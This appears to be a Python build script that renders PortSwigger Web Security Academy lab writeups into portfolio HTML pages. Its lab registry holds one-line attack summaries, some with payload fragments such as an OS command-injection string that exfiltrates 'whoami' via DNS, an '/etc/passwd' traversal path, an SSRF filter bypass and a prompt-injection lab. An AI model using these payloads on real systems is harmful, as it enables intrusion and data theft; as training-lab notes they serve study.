#!/usr/bin/env python3
"""
build_portswigger.py
Converts all 16 polished PortSwigger Web Security Academy .md writeups
into full HTML pages for OfflineDevc.github.io and copies referenced images.
"""

import os
import re
import shutil
import urllib.parse
import markdown

# ── Paths ────────────────────────────────────────────────────────────────────
SITE_DIR     = os.path.dirname(os.path.abspath(__file__))
WRITEUP_DIR  = r"c:\Users\999lu\HTB\PortSwigger\polished"
IMAGES_SRC   = r"c:\Users\999lu\HTB"
IMAGES_DST   = os.path.join(SITE_DIR, "images")
WRITEUPS_DST = os.path.join(SITE_DIR, "writeups")

os.makedirs(IMAGES_DST, exist_ok=True)
os.makedirs(WRITEUPS_DST, exist_ok=True)

# ── Ordered PortSwigger Labs Registry ────────────────────────────────────────
# (slug, md_file, display_title, category_group, difficulty, diff_class, short_badge, date, description)
LABS = [
    (
        "portswigger-lab01-idor",
        "lab01-idor.md",
        "Lab 01: Insecure Direct Object References (IDOR)",
        "Access Control & Auth",
        "Apprentice",
        "diff-easy",
        "Lab 01",
        "18 Dec 2026",
        "Exploiting missing server-side authorization on sequential live-chat transcript filenames (x.txt → 1.txt) to leak another user's credentials.",
    ),
    (
        "portswigger-lab02-multi-step-access-control",
        "lab02-multi-step-access-control.md",
        "Lab 02: Multi-Step Process with No Access Control",
        "Access Control & Auth",
        "Practitioner",
        "diff-medium",
        "Lab 02",
        "18 Dec 2026",
        "Bypassing administrative authorization on POST /admin-roles by replaying the unprotected confirmed=true confirmation step with a low-privileged session.",
    ),
    (
        "portswigger-lab03-2fa-broken-logic",
        "lab03-2fa-broken-logic.md",
        "Lab 03: 2FA Broken Logic",
        "Access Control & Auth",
        "Practitioner",
        "diff-medium",
        "Lab 03",
        "18 Dec 2026",
        "Manipulating the client-controlled verify cookie on /login2 and brute-forcing the 4-digit OTP without rate limiting to hijack a victim account.",
    ),
    (
        "portswigger-lab04-password-reset-poisoning",
        "lab04-password-reset-poisoning.md",
        "Lab 04: Password Reset Poisoning via Middleware",
        "Access Control & Auth",
        "Practitioner",
        "diff-medium",
        "Lab 04",
        "18 Dec 2026",
        "Injecting an attacker-controlled X-Forwarded-Host header into POST /forgot-password to hijack the victim's reset token via exploit server logs.",
    ),
    (
        "portswigger-lab05-insufficient-workflow-validation",
        "lab05-insufficient-workflow-validation.md",
        "Lab 05: Insufficient Workflow Validation",
        "Business Logic & API",
        "Practitioner",
        "diff-medium",
        "Lab 05",
        "19 Dec 2026",
        "Skipping payment validation on POST /cart/checkout by replaying GET /cart/order-confirmation?order-confirmed=true directly in Burp Repeater.",
    ),
    (
        "portswigger-lab06-infinite-money-logic-flow",
        "lab06-infinite-money-logic-flow.md",
        "Lab 06: Infinite Money Logic Flaw",
        "Business Logic & API",
        "Practitioner",
        "diff-medium",
        "Lab 06",
        "19 Dec 2026",
        "Chaining the reusable 30% SIGNUP30 coupon with $10 gift card purchases and full-value redemptions via Burp Macros & Intruder for unlimited credit.",
    ),
    (
        "portswigger-lab07-mass-assignment",
        "lab07-mass-assignment.md",
        "Lab 07: Exploiting a Mass Assignment Vulnerability",
        "Business Logic & API",
        "Practitioner",
        "diff-medium",
        "Lab 07",
        "20 Dec 2026",
        "Discovering the hidden chosen_discount property in GET /api/checkout and injecting percentage: 100 into POST /api/checkout to buy items for free.",
    ),
    (
        "portswigger-lab08-sspp-query-string",
        "lab08-sspp-query-string.md",
        "Lab 08: Server-Side Parameter Pollution in Query String",
        "Business Logic & API",
        "Practitioner",
        "diff-medium",
        "Lab 08",
        "20 Dec 2026",
        "Injecting %26field=reset_token into POST /forgot-password to pollute internal API query strings and extract the administrator's reset token.",
    ),
    (
        "portswigger-lab09-multi-endpoint-race-conditions",
        "lab09-multi-endpoint-race-conditions.md",
        "Lab 09: Multi-Endpoint Race Conditions",
        "Race Conditions",
        "Practitioner",
        "diff-medium",
        "Lab 09",
        "20 Dec 2026",
        "Exploiting a TOCTOU race window between POST /cart/checkout and concurrent POST /cart requests using HTTP/2 single-packet parallel groups.",
    ),
    (
        "portswigger-lab10-rate-limit-race-conditions",
        "lab10-rate-limit-race-conditions.md",
        "Lab 10: Bypassing Rate Limits via Race Conditions",
        "Race Conditions",
        "Practitioner",
        "diff-medium",
        "Lab 10",
        "20 Dec 2026",
        "Circumventing the 3-attempt login lockout on POST /login with Turbo Intruder single-packet HTTP/2 bursts to brute-force carlos's password.",
    ),
    (
        "portswigger-lab11-blind-sqli-conditional-errors",
        "lab11-blind-sqli-conditional-errors.md",
        "Lab 11: Blind SQL Injection with Conditional Errors",
        "Injection",
        "Practitioner",
        "diff-medium",
        "Lab 11",
        "20 Dec 2026",
        "Triggering conditional Oracle 1/0 runtime errors (HTTP 500 vs 200) via the TrackingId cookie to exfiltrate the 20-character admin password.",
    ),
    (
        "portswigger-lab12-blind-sqli-oob",
        "lab12-blind-sqli-oob.md",
        "Lab 12: Blind SQL Injection with OOB Exfiltration",
        "Injection",
        "Practitioner",
        "diff-medium",
        "Lab 12",
        "21 Dec 2026",
        "Using Oracle EXTRACTVALUE/xmltype XXE in TrackingId to exfiltrate the administrator password over a single Burp Collaborator DNS lookup.",
    ),
    (
        "portswigger-lab13-nosql-operator-injection",
        "lab13-nosql-operator-injection.md",
        "Lab 13: NoSQL Operator Injection (Unknown Fields)",
        "Injection",
        "Practitioner",
        "diff-medium",
        "Lab 13",
        "21 Dec 2026",
        "Injecting MongoDB $ne and $where JavaScript expressions in POST /login to enumerate Object.keys(this) and extract the hidden newPwdTkn reset token.",
    ),
    (
        "portswigger-lab14-blind-os-command-injection-oob",
        "lab14-blind-os-command-injection-oob.md",
        "Lab 14: Blind OS Command Injection (OOB Exfiltration)",
        "Injection",
        "Practitioner",
        "diff-medium",
        "Lab 14",
        "22 Dec 2026",
        "Injecting ||nslookup `whoami`.<collaborator>|| into POST /feedback/submit to exfiltrate the OS username via Burp Collaborator DNS logs.",
    ),
    (
        "portswigger-lab15-polyglot-webshell-upload",
        "lab15-polyglot-webshell-upload.md",
        "Lab 15: RCE via Polyglot Web Shell Upload",
        "File Upload & RCE",
        "Practitioner",
        "diff-medium",
        "Lab 15",
        "22 Dec 2026",
        "Embedding PHP command execution into JPEG Comment metadata using exiftool to bypass image validation and achieve RCE via /files/avatars/shell.php.",
    ),
    (
        "portswigger-lab16-webshell-race-condition",
        "lab16-webshell-race-condition.md",
        "Lab 16: Web Shell Upload via Race Condition",
        "File Upload & RCE",
        "Expert",
        "diff-hard",
        "Lab 16",
        "22 Dec 2026",
        "Winning the upload-first/validate-later race window by executing 1 POST /my-account/avatar against 9 parallel GET /files/avatars/shell2.php requests.",
    ),
    (
        "portswigger-lab17-ssrf-open-redirect",
        "lab17-ssrf-open-redirect.md",
        "Lab 17: SSRF with Filter Bypass via Open Redirection",
        "SSRF, XXE & Traversal",
        "Practitioner",
        "diff-medium",
        "Lab 17",
        "23 Dec 2026",
        "Chaining stockApi with an open redirect on /product/nextProduct?path= to reach http://192.168.0.12:8080/admin and delete carlos.",
    ),
    (
        "portswigger-lab18-ssrf-whitelist-filter",
        "lab18-ssrf-whitelist-filter.md",
        "Lab 18: SSRF with Whitelist-Based Input Filter",
        "SSRF, XXE & Traversal",
        "Expert",
        "diff-hard",
        "Lab 18",
        "23 Dec 2026",
        "Bypassing the stock.weliketoshop.net whitelist via URL parsing discrepancy (localhost%2523@stock.weliketoshop.net) to delete carlos on localhost/admin.",
    ),
    (
        "portswigger-lab19-blind-xxe-external-dtd",
        "lab19-blind-xxe-external-dtd.md",
        "Lab 19: Blind XXE via Malicious External DTD",
        "SSRF, XXE & Traversal",
        "Practitioner",
        "diff-medium",
        "Lab 19",
        "23 Dec 2026",
        "Hosting a parameter-entity malicious.dtd on the exploit server to exfiltrate /etc/hostname out-of-band via HTTPS access logs.",
    ),
    (
        "portswigger-lab20-path-traversal-start-of-path",
        "lab20-path-traversal-start-of-path.md",
        "Lab 20: Path Traversal (Validation of Start of Path)",
        "SSRF, XXE & Traversal",
        "Practitioner",
        "diff-medium",
        "Lab 20",
        "23 Dec 2026",
        "Bypassing prefix-only /var/www/images/ validation on GET /image?filename= using ../../../etc/passwd to read local OS user accounts.",
    ),
    (
        "portswigger-lab21-jwt-algorithm-confusion",
        "lab21-jwt-algorithm-confusion.md",
        "Lab 21: JWT Authentication Bypass via Algorithm Confusion",
        "JWT, OAuth, XSS & CORS",
        "Expert",
        "diff-hard",
        "Lab 21",
        "25 Dec 2026",
        "Deriving a Base64-PEM symmetric key from /jwks.json and forging an HS256 administrator JWT to access /admin and delete carlos.",
    ),
    (
        "portswigger-lab22-oauth-open-redirect",
        "lab22-oauth-open-redirect.md",
        "Lab 22: Stealing OAuth Access Tokens via Open Redirect",
        "JWT, OAuth, XSS & CORS",
        "Practitioner",
        "diff-medium",
        "Lab 22",
        "25 Dec 2026",
        "Chaining OAuth redirect_uri path traversal with /post/next?path= to steal the administrator's access_token fragment and query /me for their API key.",
    ),
    (
        "portswigger-lab23-xss-bypass-csrf",
        "lab23-xss-bypass-csrf.md",
        "Lab 23: Exploiting XSS to Bypass CSRF Defenses",
        "JWT, OAuth, XSS & CORS",
        "Practitioner",
        "diff-medium",
        "Lab 23",
        "25 Dec 2026",
        "Injecting a two-stage fetch() stored XSS payload in blog comments to extract the victim's CSRF token from /my-account and overwrite their email.",
    ),
    (
        "portswigger-lab24-dom-xss-web-messages-json",
        "lab24-dom-xss-web-messages-json.md",
        "Lab 24: DOM XSS via Web Messages and JSON.parse",
        "JWT, OAuth, XSS & CORS",
        "Practitioner",
        "diff-medium",
        "Lab 24",
        "25 Dec 2026",
        "Exploiting an unvalidated message event listener parsing JSON to inject javascript:print() via postMessage from an exploit iframe.",
    ),
    (
        "portswigger-lab25-cors-trusted-null-origin",
        "lab25-cors-trusted-null-origin.md",
        "Lab 25: CORS Vulnerability with Trusted Null Origin",
        "JWT, OAuth, XSS & CORS",
        "Apprentice",
        "diff-easy",
        "Lab 25",
        "25 Dec 2026",
        "Abusing Access-Control-Allow-Origin: null on /accountDetails via a sandboxed data: iframe to exfiltrate the administrator's API key.",
    ),
    (
        "portswigger-lab26-server-side-prototype-pollution",
        "lab26-server-side-prototype-pollution.md",
        "Lab 26: Privilege Escalation via Server-Side Prototype Pollution",
        "Prototype, Smuggling, Cache & AI",
        "Practitioner",
        "diff-medium",
        "Lab 26",
        "27 Dec 2026",
        "Injecting __proto__.isAdmin = true into POST /my-account/change-address JSON to pollute Object.prototype and unlock /admin.",
    ),
    (
        "portswigger-lab27-http-request-smuggling-capture-requests",
        "lab27-http-request-smuggling-capture-requests.md",
        "Lab 27: HTTP Request Smuggling to Capture User Requests",
        "Prototype, Smuggling, Cache & AI",
        "Practitioner",
        "diff-medium",
        "Lab 27",
        "27 Dec 2026",
        "Exploiting CL.TE desync with a smuggled POST /post/comment (Content-Length: 941) to capture the administrator's session cookie.",
    ),
    (
        "portswigger-lab28-web-cache-deception-normalization",
        "lab28-web-cache-deception-normalization.md",
        "Lab 28: Origin Server Normalization for Web Cache Deception",
        "Prototype, Smuggling, Cache & AI",
        "Practitioner",
        "diff-medium",
        "Lab 28",
        "27 Dec 2026",
        "Abusing /resources/..%2fmy-account normalization discrepancies between the CDN cache and origin server to steal carlos's cached API key.",
    ),
    (
        "portswigger-lab29-indirect-prompt-injection",
        "lab29-indirect-prompt-injection.md",
        "Lab 29: Indirect Prompt Injection",
        "Prototype, Smuggling, Cache & AI",
        "Practitioner",
        "diff-medium",
        "Lab 29",
        "27 Dec 2026",
        "Bypassing review instruction filters to poison productId=1 with an indirect prompt that triggers delete_account when carlos queries the AI chat.",
    ),
    (
        "portswigger-lab30-mcp-session-id-auth",
        "lab30-mcp-session-id-auth.md",
        "Lab 30: MCP Session ID Used for Authentication",
        "Prototype, Smuggling, Cache & AI",
        "Practitioner",
        "diff-medium",
        "Lab 30",
        "27 Dec 2026",
        "Enumerating sequential Mcp-Session-Id values on POST /mcp via get_account_details to hijack the admin session and call delete_user.",
    ),
    (
        "portswigger-lab31-graphql-private-fields",
        "lab31-graphql-private-fields.md",
        "Lab 31: Accidental Exposure of Private GraphQL Fields",
        "GraphQL, WebSocket & Deserialization",
        "Practitioner",
        "diff-medium",
        "Lab 31",
        "31 Dec 2026",
        "Scanning /graphql/v1 with InQL to discover getUser and extract the administrator password field directly from the API.",
    ),
    (
        "portswigger-lab32-graphql-brute-force-bypass",
        "lab32-graphql-brute-force-bypass.md",
        "Lab 32: Bypassing GraphQL Brute Force Protections",
        "GraphQL, WebSocket & Deserialization",
        "Practitioner",
        "diff-medium",
        "Lab 32",
        "31 Dec 2026",
        "Batching 100 aliased login mutations into a single /graphql/v1 request to bypass rate limiting and recover carlos's credentials.",
    ),
    (
        "portswigger-lab33-cross-site-websocket-hijacking",
        "lab33-cross-site-websocket-hijacking.md",
        "Lab 33: Cross-Site WebSocket Hijacking",
        "GraphQL, WebSocket & Deserialization",
        "Practitioner",
        "diff-medium",
        "Lab 33",
        "31 Dec 2026",
        "Exploiting missing CSRF and Origin validation on wss://.../chat to exfiltrate the victim's chat history and carlos's password via Collaborator.",
    ),
    (
        "portswigger-lab34-modifying-serialized-data-types",
        "lab34-modifying-serialized-data-types.md",
        "Lab 34: Modifying Serialized Data Types",
        "GraphQL, WebSocket & Deserialization",
        "Practitioner",
        "diff-medium",
        "Lab 34",
        "31 Dec 2026",
        "Abusing PHP loose comparison in a serialized User session cookie (access_token: i:0;) to impersonate administrator and delete carlos.",
    ),
    (
        "portswigger-lab35-java-deserialization-apache-commons",
        "lab35-java-deserialization-apache-commons.md",
        "Lab 35: Exploiting Java Deserialization with Apache Commons",
        "GraphQL, WebSocket & Deserialization",
        "Practitioner",
        "diff-medium",
        "Lab 35",
        "31 Dec 2026",
        "Generating a ysoserial CommonsCollections4 gadget chain in the Java session cookie to achieve RCE and delete /home/carlos/morale.txt.",
    ),
    (
        "portswigger-lab36-ssti-code-context",
        "lab36-ssti-code-context.md",
        "Lab 36: Basic Server-Side Template Injection (Code Context)",
        "SSTI, Cache Poisoning & Info Disclosure",
        "Practitioner",
        "diff-medium",
        "Lab 36",
        "01 Jan 2027",
        "Escaping Tornado's {{...}} code context with 7*7}} in blog-post-author-display to execute os.popen and delete /home/carlos/morale.txt.",
    ),
    (
        "portswigger-lab37-ssti-information-disclosure-objects",
        "lab37-ssti-information-disclosure-objects.md",
        "Lab 37: SSTI with Information Disclosure via User-Supplied Objects",
        "SSTI, Cache Poisoning & Info Disclosure",
        "Practitioner",
        "diff-medium",
        "Lab 37",
        "01 Jan 2027",
        "Fingerprinting Django in the product template editor, enumerating the settings object via Intruder, and extracting SECRET_KEY.",
    ),
    (
        "portswigger-lab38-web-cache-poisoning-unkeyed-header",
        "lab38-web-cache-poisoning-unkeyed-header.md",
        "Lab 38: Web Cache Poisoning with an Unkeyed Header",
        "SSTI, Cache Poisoning & Info Disclosure",
        "Practitioner",
        "diff-medium",
        "Lab 38",
        "01 Jan 2027",
        "Using Param Miner to find unkeyed X-Forwarded-Host on GET / and poisoning the cache to load /resources/js/tracking.js from the exploit server.",
    ),
    (
        "portswigger-lab39-parameter-cloaking",
        "lab39-parameter-cloaking.md",
        "Lab 39: Parameter Cloaking",
        "SSTI, Cache Poisoning & Info Disclosure",
        "Practitioner",
        "diff-medium",
        "Lab 39",
        "01 Jan 2027",
        "Abusing excluded utm_content and Ruby on Rails semicolon splitting (;callback=alert(1)) to poison /js/geolocate.js?callback=setCountryCookie.",
    ),
    (
        "portswigger-lab40-info-disclosure-version-control",
        "lab40-info-disclosure-version-control.md",
        "Lab 40: Information Disclosure in Version Control History",
        "SSTI, Cache Poisoning & Info Disclosure",
        "Practitioner",
        "diff-medium",
        "Lab 40",
        "01 Jan 2027",
        "Mirroring the exposed /.git/ directory with wget and inspecting git show commit diffs to recover the hard-coded ADMIN_PASSWORD.",
    ),
]

LEVEL_ORDER = [
    ("Apprentice",   "APPRENTICE",   "dot-easy",   "diff-easy"),
    ("Practitioner", "PRACTITIONER", "dot-medium", "diff-medium"),
    ("Expert",       "EXPERT",       "dot-hard",   "diff-hard"),
]

# ── Sidebar Generator ────────────────────────────────────────────────────────
def generate_sidebar_html(current_slug):
    groups = {lvl: [] for lvl, _, _, _ in LEVEL_ORDER}
    for slug, _, title, cat, diff, diff_cls, short_badge, _, _ in LABS:
        groups[diff].append((slug, title, short_badge))

    html = [
        '<aside class="writeup-sidebar" id="sidebar">',
        '  <div class="sidebar-author-box">',
        '    <div class="sidebar-author-name">Kun Poonkasetvatana</div>',
        '    <div class="sidebar-author-meta">',
        '      <span class="author-badge-tag">@OfflineDevc</span>',
        '      <span class="author-badge-thm">PortSwigger Labs</span>',
        '    </div>',
        '  </div>',
        '  <div class="sidebar-header">',
        '    <span>PORTSWIGGER LABS</span>',
        f'    <span>{len(LABS)} LABS</span>',
        '  </div>',
        '  <nav class="sidebar-menu">',
    ]

    for lvl_key, label, dot_cls, badge_cls in LEVEL_ORDER:
        items = groups[lvl_key]
        lab_word = "LAB" if len(items) == 1 else "LABS"
        html.append('    <div class="sidebar-group">')
        html.append('      <div class="sidebar-group-header">')
        html.append(f'        <div class="group-left"><span class="diff-indicator {dot_cls}"></span><span>{label}</span></div>')
        html.append(f'        <span class="badge {badge_cls}">{len(items)} {lab_word}</span>')
        html.append('      </div>')
        html.append('      <ul class="sidebar-list">')
        for slug, title, short_badge in items:
            active_cls = " active" if slug == current_slug else ""
            short_title = title.split(": ", 1)[-1]
            html.append(f'        <li class="sidebar-item{active_cls}">')
            html.append(f'          <a href="{slug}.html" class="sidebar-link" title="{title}">')
            html.append('            <span class="sidebar-item-bullet"></span>')
            html.append(f'            <span class="sidebar-item-title">{short_title}</span>')
            html.append(f'            <span class="sidebar-os-badge">{short_badge}</span>')
            html.append('          </a>')
            html.append('        </li>')
        html.append('      </ul>')
        html.append('    </div>')

    html.extend([
        '  </nav>',
        '  <div style="margin-top: 24px; padding-top: 14px; border-top: 1px solid var(--border-light);">',
        '    <a href="../index.html#portswigger" class="back-link">',
        '      <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M19 12H5M12 19l-7-7 7-7"/></svg>',
        '      <span>Back to Portfolio Grid</span>',
        '    </a>',
        '  </div>',
        '</aside>',
    ])
    return '\n'.join(html)

# ── Next / Previous Navigation ───────────────────────────────────────────────
def generate_pagination_html(current_index):
    n = len(LABS)
    prev_idx = (current_index - 1) % n
    next_idx = (current_index + 1) % n

    prev_slug, _, prev_title, prev_cat, prev_sev, _, _, _, _ = LABS[prev_idx]
    next_slug, _, next_title, next_cat, next_sev, _, _, _, _ = LABS[next_idx]

    return f"""
    <nav class="writeup-pagination">
      <a href="{prev_slug}.html" class="pagination-card">
        <span class="pagination-sub">← PREVIOUS LAB</span>
        <span class="pagination-title">{prev_title}</span>
        <div class="pagination-badges-row">
          <span class="pagination-badge">{prev_sev}</span>
          <span class="pagination-badge">{prev_cat}</span>
        </div>
      </a>
      <a href="{next_slug}.html" class="pagination-card" style="text-align: right;">
        <span class="pagination-sub">NEXT LAB →</span>
        <span class="pagination-title">{next_title}</span>
        <div class="pagination-badges-row" style="justify-content: flex-end;">
          <span class="pagination-badge">{next_sev}</span>
          <span class="pagination-badge">{next_cat}</span>
        </div>
      </a>
    </nav>
    """

# ── Preprocess Markdown ──────────────────────────────────────────────────────
IMG_RE = re.compile(r'!\[\[([^\]]+\.png)\]\]', re.IGNORECASE)

def preprocess_markdown(text, images_used, title=""):
    counter = [0]
    def replace_img(m):
        counter[0] += 1
        fname = m.group(1).strip()
        images_used.add(fname)
        encoded = urllib.parse.quote(fname)
        alt = f"Evidence {counter[0]} — {title}" if title else f"Evidence {counter[0]}"
        return f'![{alt}](../images/{encoded})'
    return IMG_RE.sub(replace_img, text)

# ── Headings & Table of Contents Generator ───────────────────────────────────
def process_headings_and_generate_toc(html_content):
    headings = []
    used_ids = set()

    def make_id(title_text):
        cleaned = re.sub(r'<[^>]+>', '', title_text).strip()
        slug = re.sub(r'[^a-zA-Z0-9\s_-]', '', cleaned).strip().lower()
        slug = re.sub(r'[\s_]+', '-', slug) or "section"
        orig_slug = slug
        counter = 1
        while slug in used_ids:
            slug = f"{orig_slug}-{counter}"
            counter += 1
        used_ids.add(slug)
        return slug

    def replace_h2_h3(match):
        tag = match.group(1).lower()
        attrs = match.group(2)
        inner = match.group(3)
        id_match = re.search(r'id=["\']([^"\']+)["\']', attrs)
        heading_id = id_match.group(1) if id_match else make_id(inner)
        clean_title = re.sub(r'<[^>]+>', '', inner).strip()
        headings.append((tag, heading_id, clean_title))
        return f'<{tag} id="{heading_id}"{attrs}>{inner}</{tag}>'

    pattern = re.compile(r'<(h[23])(\s*[^>]*)>(.*?)</\1>', re.IGNORECASE | re.DOTALL)
    modified_html = pattern.sub(replace_h2_h3, html_content)

    toc_html_list = [
        '<aside class="toc-sidebar">',
        '  <div class="toc-title">ON THIS PAGE</div>',
        '  <ul class="toc-menu">',
    ]
    for tag, heading_id, title in headings:
        indent = ' style="padding-left: 12px; font-size: 12.5px;"' if tag == 'h3' else ''
        toc_html_list.append(f'    <li{indent}><a href="#{heading_id}" class="toc-link">{title}</a></li>')
    if not headings:
        toc_html_list.append('    <li><a href="#overview" class="toc-link">Top of Article</a></li>')
    toc_html_list.extend(['  </ul>', '</aside>'])
    return modified_html, '\n'.join(toc_html_list)

# ── Page HTML Template ───────────────────────────────────────────────────────
def render_page(index, slug, title, cat, severity, sev_cls, short_badge, date, desc, content_html):
    sidebar_html = generate_sidebar_html(slug)
    pagination_html = generate_pagination_html(index)
    modified_content, toc_html = process_headings_and_generate_toc(content_html)

    return f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8"/>
  <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
  <title>{title} — PortSwigger Writeup | Kun Poonkasetvatana</title>
  <meta name="description" content="{desc}" />
  <meta property="og:type" content="article" />
  <meta property="og:title" content="{title} — PortSwigger Writeup" />
  <meta property="og:description" content="{desc}" />
  <meta name="twitter:card" content="summary" />
  <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 64 64'%3E%3Crect width='64' height='64' rx='14' fill='%2316191E'/%3E%3Ctext x='50%25' y='55%25' dominant-baseline='middle' text-anchor='middle' font-family='monospace' font-size='28' font-weight='bold' fill='%234ADE80'%3E%3E_%3C/text%3E%3C/svg%3E" />
  <!-- Immediate Theme Application (Prevents FOUT) -->
  <script>
    (function() {{
      try {{
        var theme = localStorage.getItem('theme');
        if (theme) {{
          document.documentElement.setAttribute('data-theme', theme);
        }} else if (window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) {{
          document.documentElement.setAttribute('data-theme', 'dark');
        }}
      }} catch (e) {{}}
    }})();
  </script>
  <link rel="stylesheet" href="../style.css?v=6.5"/>
  <link rel="preconnect" href="https://fonts.googleapis.com"/>
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin/>
  <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600&family=Inter:wght@400;500;600;700;800&family=Sarabun:wght@300;400;500;600&display=swap" rel="stylesheet"/>
</head>
<body class="writeup-page">

  <!-- TOP NAVBAR -->
  <nav class="navbar">
    <div class="nav-inner">
      <a href="../index.html" class="nav-logo">
        <span class="logo-badge">&gt;</span> Kun Poonkasetvatana
        <span class="logo-handle">(@OfflineDevc)</span>
      </a>
      <div class="nav-links">
        <a href="../index.html" class="nav-link-item">Home</a>
        <a href="../index.html#writeups" class="nav-link-item">THM</a>
        <a href="../index.html#portswigger" class="nav-link-item active">PortSwigger</a>
        <a href="../index.html#about" class="nav-link-item">About</a>

        <!-- Theme Toggle Button -->
        <button class="theme-toggle-btn" id="themeToggle" type="button" aria-label="Toggle Dark/Light Mode" title="Toggle Dark/Light Mode">
          <svg class="sun-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
            <circle cx="12" cy="12" r="5"></circle>
            <line x1="12" y1="1" x2="12" y2="3"></line>
            <line x1="12" y1="21" x2="12" y2="23"></line>
            <line x1="4.22" y1="4.22" x2="5.64" y2="5.64"></line>
            <line x1="18.36" y1="18.36" x2="19.78" y2="19.78"></line>
            <line x1="1" y1="12" x2="3" y2="12"></line>
            <line x1="21" y1="12" x2="23" y2="12"></line>
            <line x1="4.22" y1="19.78" x2="5.64" y2="18.36"></line>
            <line x1="18.36" y1="5.64" x2="19.78" y2="4.22"></line>
          </svg>
          <svg class="moon-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
            <path d="M21 12.79A9 9 0 1 1 11.21 3 7 7 0 0 0 21 12.79z"></path>
          </svg>
        </button>

        <div class="nav-social-pills">
          <a href="https://tryhackme.com/p/Distowel" target="_blank" rel="noopener" class="pill-social" title="TryHackMe Profile">THM</a>
          <a href="https://profile.hackthebox.com/profile/01a11ceb-de8c-7382-a00c-8fab28836ef1" target="_blank" rel="noopener" class="pill-social" title="HackTheBox Profile">HTB</a>
          <a href="https://www.linkedin.com/in/kun-poonkasetvatana-4b6317326/" target="_blank" rel="noopener" class="pill-social" title="LinkedIn Profile">IN</a>
          <a href="https://github.com/OfflineDevc" target="_blank" rel="noopener" class="pill-social" title="GitHub Profile">GH</a>
        </div>
      </div>
    </div>
  </nav>

  <!-- WRITEUP HERO HEADER -->
  <header class="writeup-hero">
    <div class="writeup-hero-inner">
      <div class="hero-top-meta">
        <a href="../index.html#portswigger" class="back-link">
          <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><path d="M19 12H5M12 19l-7-7 7-7"/></svg>
          All PortSwigger Labs
        </a>
        <div class="author-hero-pill">
          <span class="author-live-dot"></span>
          <span>Author: <strong>Kun Poonkasetvatana</strong> (@OfflineDevc) · Published: {date}</span>
        </div>
      </div>

      <div class="hero-main-row">
        <div class="hero-title-group">
          <span class="room-platform-badge">PORTSWIGGER WEB SECURITY ACADEMY</span>
          <h1 class="writeup-title">{title}</h1>
          <p class="writeup-room-desc">{desc}</p>
        </div>

        <div class="writeup-badges">
          <span class="badge {sev_cls}">{severity}</span>
          <span class="badge badge-os">{cat}</span>
          <span class="badge badge-platform">PortSwigger</span>
        </div>
      </div>
    </div>
  </header>

  <!-- MOBILE SIDEBAR TOGGLE BAR -->
  <div class="mobile-sidebar-bar">
    <button class="mobile-sidebar-toggle" id="sidebarToggle" type="button">
      <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><line x1="3" y1="12" x2="21" y2="12"></line><line x1="3" y1="6" x2="21" y2="6"></line><line x1="3" y1="18" x2="21" y2="18"></line></svg>
      <span>Browse PortSwigger Labs</span>
    </button>
    <span style="font-size: 13px; font-weight: 500; color: var(--text-secondary);">{short_badge} ({cat})</span>
  </div>

  <!-- BACKDROP OVERLAY FOR MOBILE SIDEBAR -->
  <div class="sidebar-overlay" id="sidebarOverlay"></div>

  <!-- MAIN THREE-COLUMN LAYOUT -->
  <div class="writeup-layout">
    {sidebar_html}

    <main class="writeup-main">
      <article class="writeup-content">
{modified_content}
      </article>

      <!-- PREV / NEXT NAVIGATION -->
      {pagination_html}
    </main>

    {toc_html}
  </div>

  <!-- FOOTER -->
  <footer class="footer">
    <div class="footer-inner">
      <p style="font-weight: 600; color: var(--text-main); margin-bottom: 6px;">Security Research &amp; Writeups Archive</p>
      <p class="footer-copy">Built with classic minimalist design by <a href="https://github.com/OfflineDevc" target="_blank">OfflineDevc</a> ·
         <a href="https://tryhackme.com/p/Distowel" target="_blank">TryHackMe</a> ·
         <a href="https://profile.hackthebox.com/profile/01a11ceb-de8c-7382-a00c-8fab28836ef1" target="_blank">HackTheBox</a> ·
         <a href="https://www.linkedin.com/in/kun-poonkasetvatana-4b6317326/" target="_blank">LinkedIn</a></p>
    </div>
  </footer>

  <script src="../script.js?v=6.5"></script>
</body>
</html>
"""

# ── Build All 16 PortSwigger Writeups ────────────────────────────────────────
md_ext = ['fenced_code', 'tables', 'nl2br', 'sane_lists']

total_images = 0
missing_images = []

for idx, (slug, md_file, title, cat, severity, sev_cls, short_badge, date, desc) in enumerate(LABS):
    md_path = os.path.join(WRITEUP_DIR, md_file)
    with open(md_path, 'r', encoding='utf-8') as f:
        raw_md = f.read()

    images_used = set()
    cleaned_md = preprocess_markdown(raw_md, images_used, title)
    content_html = markdown.markdown(cleaned_md, extensions=md_ext)
    full_html = render_page(idx, slug, title, cat, severity, sev_cls, short_badge, date, desc, content_html)

    out_path = os.path.join(WRITEUPS_DST, f"{slug}.html")
    with open(out_path, 'w', encoding='utf-8') as f:
        f.write(full_html)

    for img_name in images_used:
        src = os.path.join(IMAGES_SRC, img_name)
        dst = os.path.join(IMAGES_DST, img_name)
        if os.path.exists(src):
            shutil.copy2(src, dst)
            total_images += 1
        else:
            missing_images.append((slug, img_name))

    print(f"  [{idx+1:02d}/16] {title} -> {slug}.html ({len(images_used)} imgs)")

print(f"\nDone! Generated 16 PortSwigger HTML writeups and copied {total_images} images.")
if missing_images:
    print("MISSING IMAGES:", missing_images)
